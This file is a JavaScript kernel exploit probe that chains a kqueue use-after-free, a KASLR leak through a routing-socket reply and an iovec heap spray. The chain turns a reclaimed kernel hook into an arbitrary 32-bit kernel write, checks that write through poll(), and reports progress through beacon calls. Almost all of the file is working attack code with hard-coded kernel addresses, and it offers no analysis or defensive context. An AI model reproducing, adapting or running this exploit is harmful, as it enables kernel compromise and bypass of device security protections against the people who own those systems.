// probe381 — EVFILT -15 UAF -> non-fatal kernel write oracle.
//
// Instead of a CFI-fatal canary, use the in-set thunk 0x80472868
// (jmp 0x80e30f60: mov dword [rdi], esi; ret). The worker sets
//   rdi = ta_context = iov[6].base,  esi = ta_pending = iov[5].base & 0xffff
// so a reclaimed hook performs write32(iov[6].base, iov[5].base & 0xffff).
//
// Target: the global compared against poll() nfds (0xffffffff83b60428).
// Writing 1 makes poll(pfds, 2, 0) fail with EINVAL. KASLR slide comes from
// the RTM_GET leak (reply+0x170 / +0x180).
//
// R0  kqA, kqC, AF_ROUTE socket, socketpair
// R1  fill the socketpair; RTM_GET leak into reply
// R2  uniform calibration on kqA (proven burst shape), close
// R3  baseline poll(pfds,2,0)                 -> expect 0
// R4  burst + close + blocking sendmsg with the write-thunk iovecs
// R5  poll(pfds,2,0)                          -> EINVAL if the write landed
// R6  nanosleep(50ms) + poll again
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, socket: 97, write: 4, recvfrom: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const K = 1200, BASE_NS = 100000, CAL_NS = 200000;
const P381_SOL_SOCKET = 0xffff, P381_SO_SNDBUF = 0x1001, P381_SO_SNDTIMEO = 0x1005, P381_MSG_DONTWAIT = 0x80;
const P381_SCG = 0xffffffff83b5c310n, P381_RET180 = 0xffffffff80d08650n;
const P381_THUNK0 = 0xffffffff80472868n, P381_MAXF0 = 0xffffffff83b60428n;
let ch = 0, tsArr = 0, iov = 0, msg = 0, sv = 0, sndbuf = 0, timeo = 0;
let pfds = 0, opt = 0, rtmts = 0, sleep50 = 0, clk0 = 0, clk1 = 0;
let kqA = -1, kqC = -1, rtmFd = -1, sv0 = -1, sv1 = -1;
let aNs = 1000, calOk = -1, calArm = -2, calCls = -2;
let leakOk = 0, P381_SLIDE = 0n, rtmRecv = -2;
let basePoll = -2, postPoll = -2, postErr = -1, latePoll = -2, lateErr = -1;
let armC = -2, closeC = -2, sendC = -2, sendErr = -1, skip = 0;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  const msgLen = 0x1f0;
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, msgLen);
  write8(ch + 2, 5);
  write8(ch + 3, 4);
  write32(ch + 12, 0x41);
  write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58);
  write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff);
  write8(ch + 0xf1, 28);
}
function buildIov() {
  const thunk = P381_THUNK0 + P381_SLIDE;
  const target = P381_MAXF0 + P381_SLIDE;
  const cancel = ((1n << 64n) - thunk + 1n) & 0xffffffffffffffffn;
  const low = BigInt(ch) & 0xffffn;
  const off = Number((1n - low) & 0xffffn);
  const pend = ch + off; // low 16 bits == 1 -> ta_pending == 1
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);   write64(iov + 0 * 16 + 8, cancel);
  write64(iov + 5 * 16, pend); write64(iov + 5 * 16 + 8, thunk);
  write64(iov + 6 * 16, target); write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildPfds() {
  write32(pfds, sv0); write32(pfds + 4, 0);
  write32(pfds + 8, sv1); write32(pfds + 12, 0);
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  iov = malloc(112); msg = malloc(0x30); sv = malloc(8);
  sndbuf = malloc(8); timeo = malloc(16); pfds = malloc(16);
  opt = malloc(16); rtmts = malloc(16); sleep50 = malloc(16);
  clk0 = malloc(16); clk1 = malloc(16);
  write32(sndbuf, 1024);
  write64(timeo, 0n); write64(timeo + 8, 200000n);
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  write64(sleep50, 0n); write64(sleep50 + 8, 50000000n);
  globalThis.POC_ROUNDS = 7;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    const plan = [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P381_SOL_SOCKET, P381_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P381_SOL_SOCKET, P381_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' }];
    for (let i = 0; i < 8; i++) plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 4096, P381_MSG_DONTWAIT, 0, 0], tag: 'fill' + i });
    plan.push({ rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' });
    plan.push({ rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' });
    plan.push({ rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' });
    plan.push({ rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) {
    fillCalib();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    buildPfds();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 2, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) {
    if (!leakOk) { skip = 1; return [{ address: t.errno_fn, args: [], tag: 'errno' }]; }
    fillBurst(); buildIov();
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armC' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeC' },
      { rax: SYS.sendmsg, address: t.syscall_wrapper, args: [sv0, msg, 0], tag: 'sendmsg' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 5) {
    buildPfds();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 2, 0], tag: 'postPoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep50, 0], tag: 'lateSleep' },
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pfds, 2, 0], tag: 'latePoll' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); rtmFd = num(v[3]);
    try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) {
    rtmRecv = num(v[14]);
    try {
      const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
      const s1 = a - P381_SCG;
      const s2 = b - P381_RET180;
      const plausible = (x) => x >= 0n && x < 0x80000000n;
      if (plausible(s1) && s1 === s2) { P381_SLIDE = s1; leakOk = 1; } else { leakOk = 0; }
      beacon('P381L', `recv=${rtmRecv}|a=0x${a.toString(16)}|b=0x${b.toString(16)}|slide=0x${P381_SLIDE.toString(16)}|ok=${leakOk}`);
    } catch (x) { leakOk = 0; beacon('P381L', `recv=${rtmRecv}|readfail|ok=0`); }
    return false;
  }
  if (R === 2) {
    calArm = num(v[2]); calCls = num(v[4]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else { calOk = 0; }
    } catch (x) { calOk = -1; }
    beacon('P381CAL', `a=${aNs.toFixed(2)}ns|ok=${calOk}`);
    return false;
  }
  if (R === 3) {
    basePoll = num(v[1]);
    beacon('P381P0', `basePoll=${basePoll}`);
    return false;
  }
  if (R === 4) {
    if (skip) { beacon('P381C', `skip=1`); return false; }
    armC = num(v[1]); closeC = num(v[2]); sendC = num(v[3]);
    const ep = v[4]; if (ep !== null && ep !== undefined) sendErr = errnoAt(ep);
    beacon('P381C', `arm=${armC}|close=${closeC}|send=${sendC}|errno=${sendErr}`);
    return false;
  }
  if (R === 5) {
    postPoll = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) postErr = errnoAt(ep);
    beacon('P381P1', `postPoll=${postPoll}|errno=${postErr}`);
    return false;
  }
  latePoll = num(v[2]);
  const ep = v[3]; if (ep !== null && ep !== undefined) lateErr = errnoAt(ep);
  beacon('P381P2', `latePoll=${latePoll}|errno=${lateErr}`);
  return false;
}
function poc_finish() {
  beacon('P381', `slide=0x${P381_SLIDE.toString(16)}|leak=${leakOk}|a=${aNs.toFixed(1)}|base=${basePoll}|post=${postPoll}/${postErr}|late=${latePoll}/${lateErr}|send=${sendC}/${sendErr}`);
}
